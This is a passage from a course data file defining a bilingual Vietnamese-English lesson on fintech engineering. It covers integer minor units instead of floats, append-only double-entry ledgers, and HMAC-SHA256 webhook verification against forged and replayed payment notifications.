            flows: [{ edgeId: 'e1', kind: 'response', count: 2 }],
          },
        },
      ],
    },

    // =========================================================================
    // LESSON 3: FINTECH DOUBLE-ENTRY LEDGER & WEBHOOK SECURITY
    // =========================================================================
    {
      id: 'double-entry-ledger',
      chapterId: 'security',
      title: { vi: 'Hệ Thống Tiền Tệ: Sổ Cái Kép (Double-Entry) & Bảo Mật Webhook', en: 'Fintech Systems: Double-Entry Ledgers & Webhook HMAC' },
      subtitle: {
        vi: 'Vì sao cấm tuyệt đối dùng Float lưu tiền, cách xây Sổ Cái Kép bất biến (Σ = 0) để không lệch 1 xu, và xác thực Webhook chống giả mạo.',
        en: 'Why floats break accounting, how immutable Double-Entry Ledgers guarantee Σ = 0, and HMAC-SHA256 webhook verification.',
      },
      duration: '9 min',
      level: 'Senior',
      goals: [
        { vi: 'Loại bỏ sai số dấu phẩy động (`0.1 + 0.2 !== 0.3`) bằng INT64 Minor Units', en: 'Eliminate IEEE-754 float drift using INT64 Minor Units (cents)' },
        { vi: 'Thiết kế Sổ Cái Kép Append-Only (bất biến, tổng Nợ + Có = 0) kiểm toán 100%', en: 'Design an Append-Only Double-Entry Ledger where Σ(debits + credits) = 0' },
        { vi: 'Xác thực Webhook bằng HMAC-SHA256 Constant-Time Compare + Anti-Replay Timestamp', en: 'Verify webhooks via constant-time HMAC-SHA256 + replay window' },
      ],
      steps: [
        {
          shortLabel: { vi: 'Sai Số Float!', en: 'Float Drift!' },
          badge: { text: { vi: 'Cạm bẫy 1', en: 'Problem' }, tone: 'problem' },
          title: { vi: 'Cấm kỵ #1 của Fintech: Lưu tiền bằng `FLOAT` / `DOUBLE`!', en: 'Fintech Sin #1: Storing Money in IEEE-754 `FLOAT` / `DOUBLE`!' },
          paragraphs: [
            {
              vi: 'Thử gõ `0.1 + 0.2` trong JavaScript/Python/Go — máy tính trả về **`0.30000000000000004`**! Qua 1 triệu giao dịch thu phí 2.9%, sai số làm tròn tích tụ khiến cuối tháng báo cáo kế toán **lệch hàng triệu đồng** không biết đi đâu mất!\n\n**Quy tắc bất biến**: Luôn lưu tiền bằng **Số nguyên 64-bit (`BIGINT` / `INT64`) theo đơn vị nhỏ nhất** (ví dụ: `\$19.99` lưu là `1999` cents, `50,000đ` lưu là `50000` VND) hoặc kiểu `DECIMAL(19, 4)` của Database!',
              en: '`0.1 + 0.2 === 0.30000000000000004`! Across 1M transactions, floating-point drift breaks audits. Always store money as **INT64 minor units** (`\$19.99` → `1999` cents) or SQL `NUMERIC(19, 4)`!',
            },
          ],
          metrics: [
            { label: { vi: 'FLOAT 0.1+0.2', en: 'Float Math' }, value: '0.30000000000000004!', level: 'bad' },
            { label: { vi: 'INT64 Cents', en: 'INT64 Cents' }, value: '10 + 20 = 30 ✓', level: 'good' },
          ],
          scene: {
            nodes: [
              { id: 'app', kind: 'app', label: 'Billing Engine', sublabel: 'INT64 Minor Units', gx: -2, gy: 0.6, state: 'ok', badge: 'BIGINT' },
              { id: 'db', kind: 'db', label: 'Finance DB', sublabel: 'amount_cents: 1999', gx: 1.6, gy: 0.6, state: 'ok' },
            ],
            edges: [{ id: 'e1', from: 'app', to: 'db', tone: 'good', label: '0 sai số' }],
            flows: [{ edgeId: 'e1', kind: 'response', count: 2 }],
          },
        },
        {
          shortLabel: { vi: 'Bẫy Ghi Đè', en: 'Mutable Trap' },
          badge: { text: { vi: 'Cạm bẫy 2', en: 'Problem' }, tone: 'problem' },
          title: { vi: 'Tại sao cột `users.balance` ghi đè trực tiếp là cơn ác mộng kiểm toán?', en: 'Why Overwriting a Single `users.balance` Column Is an Audit Nightmare!' },
          analogy: {
            vi: 'Kế toán dùng **bút chì tẩy sạch số dư cũ rồi viết đè số mới**: khi khách khiếu nại "sao ví tôi hụt 500k?", cả công ty **không có bất kỳ bằng chứng nào** cho biết ai đã trừ, lúc nào và tiền chảy sang ví nào!',
            en: 'Erasing the old balance in pencil and writing a new number leaves zero trail when a customer asks "where did my \$500 go?"!',
          },
          paragraphs: [
            {
              vi: 'Nếu chỉ dùng `UPDATE users SET balance = balance - 500`, 1 bug nhỏ hoặc 1 thao tác sửa tay sẽ làm tiền **tự sinh ra hoặc tự biến mất** mà không thể đối soát lại được!',
              en: 'Mutable balance columns let bugs silently create or destroy money with zero forensic trail!',
            },
          ],
          metrics: [
            { label: { vi: 'Khả năng đối soát', en: 'Auditability' }, value: '0% (Mù lịch sử)', level: 'bad' },
          ],
          scene: {
            nodes: [
              { id: 'api', kind: 'app', label: 'UPDATE balance', sublabel: 'ghi đè số cũ!', gx: -2, gy: 0.6, state: 'warn' },
              { id: 'db', kind: 'db', label: 'Mutable Balance', sublabel: 'Mất dấu vết tiền!', gx: 1.6, gy: 0.6, state: 'hot', pill: { text: 'KHÔNG ĐỐI SOÁT ĐƯỢC!', tone: 'bad' } },
            ],
            edges: [{ id: 'e1', from: 'api', to: 'db', tone: 'bad', label: 'tẩy xóa cũ' }],
            flows: [{ edgeId: 'e1', kind: 'fail', count: 2 }],
          },
        },
        {
          shortLabel: { vi: 'Sổ Cái Kép Σ=0', en: 'Double-Entry' },
          badge: { text: { vi: 'Chuẩn Ngân Hàng', en: 'Fix' }, tone: 'fix' },
          title: { vi: 'Sổ Cái Kép Bất Biến (Append-Only Double-Entry Ledger): Tổng cả hệ thống LUÔN = 0!', en: 'Append-Only Double-Entry Ledger: Every Transaction Sums to Exactly Zero!' },
          paragraphs: [
            {
              vi: 'Bí mật kế toán 500 năm tuổi: **Tiền không bao giờ tự sinh ra hay biến mất — nó chỉ chảy từ tài khoản này sang tài khoản khác**! Mỗi giao dịch luôn ghi ít nhất **2 dòng bất biến (không bao giờ UPDATE/DELETE)**:\n• Ví Alice: **`-500,000`** (Debit)\n• Ví Bob: **`+490,000`** (Credit)\n• Ví Phí Sàn: **`+10,000`** (Credit)\n→ Tổng 3 dòng: `-500k + 490k + 10k = 0`! Muốn hoàn tiền? Ghi thêm cặp bút toán đảo ngược mới!',
              en: 'Money is never created or destroyed — it only moves! Every transfer appends **immutable rows** whose sum is strictly **0** (`Alice -500k`, `Bob +490k`, `Fee +10k`). Refunds append a reversing entry — never `DELETE`!',
            },
          ],
          codeCompare: {
            lang: 'sql',
            bad: `-- ❌ Ghi đè trực tiếp -> Mất lịch sử, lệch sổ không biết tại sao!\nUPDATE wallets SET balance = balance - 500000 WHERE user_id = 'alice';`,
            good: `-- ✅ Sổ Cái Kép Append-Only: Σ(amount) trong cùng tx_id LUÔN = 0!\nINSERT INTO ledger_entries (tx_id, account_id, amount_cents) VALUES\n  ('tx_901', 'user_alice', -500000),\n  ('tx_901', 'user_bob',   +490000),\n  ('tx_901', 'platform_fee', +10000);\n-- Kiểm toán tự động mỗi đêm: SELECT SUM(amount_cents) FROM ledger_entries; => 0!`,
          },
          changes: [
            { kind: 'add', text: { vi: 'Chuyển sang bảng `ledger_entries` Append-Only (chặn UPDATE/DELETE)', en: 'Moved to immutable Append-Only `ledger_entries` table' } },
            { kind: 'mod', text: { vi: 'Mọi giao dịch đảm bảo bất biến `Σ(amount) = 0`', en: 'Enforced mathematical invariant `Σ(amount) = 0`' } },
          ],
          metrics: [
            { label: { vi: 'Bất biến kiểm toán', en: 'Audit Sum' }, value: 'Σ = 0 (Khớp 100%)', level: 'good' },
            { label: { vi: 'Truy vết', en: 'Trail' }, value: 'Bất biến 100%', level: 'good' },
          ],
          scene: {
            nodes: [
              { id: 'api', kind: 'app', label: 'Ledger Service', sublabel: 'Σ(tx) === 0 ✓', gx: -2.2, gy: 0.6, state: 'ok', badge: 'APPEND-ONLY' },
              { id: 'db', kind: 'db', label: 'Double-Entry DB', sublabel: 'Alice -500 | Bob +490 | Fee +10', gx: 1.4, gy: 0.6, state: 'ok', badge: 'Σ = 0' },
            ],
            edges: [{ id: 'e1', from: 'api', to: 'db', tone: 'good', label: 'INSERT immutable' }],
            flows: [{ edgeId: 'e1', kind: 'response', count: 2 }],
          },
        },
        {
          shortLabel: { vi: 'Webhook HMAC', en: 'Webhook HMAC' },
          badge: { text: { vi: 'Bảo mật Webhook', en: 'Fix' }, tone: 'fix' },
          title: { vi: 'Bảo mật Webhook Thanh Toán: Chặn hacker gửi giả lệnh "Đã thanh toán 100 triệu"!', en: 'Securing Payment Webhooks: Stop Fake "Paid \$10,000" Requests!' },
          paragraphs: [
            {
              vi: 'Endpoint `/webhooks/stripe` của bạn mở công khai ra Internet. Nếu bạn không xác thực chữ ký, bất kỳ ai cũng dùng `curl` gửi JSON `{"status": "PAID", "amount": 100000000}` để nạp tiền miễn phí!\n\n**3 bước xác thực Webhook bắt buộc**:\n1. Tính `HMAC-SHA256(secret, timestamp + "." + rawBody)` từ **raw bytes gốc** (chưa `JSON.parse`).\n2. So sánh chữ ký bằng **`crypto.timingSafeEqual`** (chống Timing Attack).\n3. Kiểm tra `|now - timestamp| < 300s` (chống Replay Attack) + lưu `event_id` chống gửi trùng!',
              en: 'Verify every payment webhook in 3 steps: (1) Compute `HMAC-SHA256` over raw request bytes + timestamp, (2) compare with **`timingSafeEqual`**, and (3) reject timestamps older than 5 minutes + deduplicate `event_id`!',
            },
          ],
          metrics: [
            { label: { vi: 'Chữ ký', en: 'Signature' }, value: 'HMAC-SHA256', level: 'good' },
            { label: { vi: 'Chống Replay', en: 'Anti-Replay' }, value: '±5m + event_id', level: 'good' },
          ],
          scene: {
            nodes: [
              { id: 'atk', kind: 'client', label: 'Fake curl', sublabel: 'chữ ký sai!', gx: -2.2, gy: -0.6, state: 'hot' },
              { id: 'str', kind: 'cloud', label: 'Stripe / Bank', sublabel: 'HMAC-SHA256 ✓', gx: -2.2, gy: 1.4, state: 'ok' },
              { id: 'gw', kind: 'gateway', label: 'HMAC Verifier', sublabel: 'timingSafeEqual + 5m', gx: 0.2, gy: 0.4, state: 'active', badge: 'VERIFIED' },
              { id: 'db', kind: 'db', label: 'Ledger DB', sublabel: 'chỉ nhận tin thật', gx: 2.3, gy: 0.4, state: 'ok' },
            ],
            edges: [
              { id: 'e1', from: 'atk', to: 'gw', tone: 'bad', label: '401 Rejected!' },
              { id: 'e2', from: 'str', to: 'gw', tone: 'good', label: 'valid HMAC' },
              { id: 'e3', from: 'gw', to: 'db', tone: 'good' },
            ],
            flows: [
              { edgeId: 'e1', kind: 'fail', count: 1 },
              { edgeId: 'e2', kind: 'response', count: 2 },
            ],
          },
        },
        {
          shortLabel: { vi: 'Tổng Kết', en: 'Recap' },
          badge: { text: { vi: 'Tư duy cốt lõi', en: 'Recap' }, tone: 'recap' },
          title: { vi: 'Bộ chuẩn Fintech không bao giờ sai 1 đồng', en: 'The Zero-Drift Fintech Standard' },
          paragraphs: [
            {
              vi: '• **INT64 Minor Units** (không bao giờ dùng Float).\n• **Append-Only Double-Entry Ledger** (`Σ = 0`, sai thì ghi bút toán đảo, không sửa xóa).\n• **HMAC-SHA256 + `timingSafeEqual` + 5m Replay Window + Idempotency** cho mọi Webhook tiền tệ.',
              en: '• **INT64 Minor Units** (never Floats).\n• **Append-Only Double-Entry Ledger** (`Σ = 0`).\n• **Constant-time HMAC + Replay Window + Idempotency** for every webhook.',
            },
          ],
          metrics: [
            { label: { vi: 'Sai số kế toán', en: 'Ledger Drift' }, value: '0.00 đ ✓', level: 'good' },
          ],
          scene: {
            nodes: [
              { id: 'a', kind: 'gateway', label: 'HMAC + Idempotent', sublabel: 'đầu vào sạch', gx: -1.8, gy: 0.6, state: 'ok' },
              { id: 'b', kind: 'db', label: 'INT64 Ledger Σ=0', sublabel: 'kiểm toán 100%', gx: 1.6, gy: 0.6, state: 'ok' },
            ],
            edges: [{ id: 'e1', from: 'a', to: 'b', tone: 'good' }],
            flows: [{ edgeId: 'e1', kind: 'response', count: 2 }],
          },
        },
      ],
    },
  ],
};
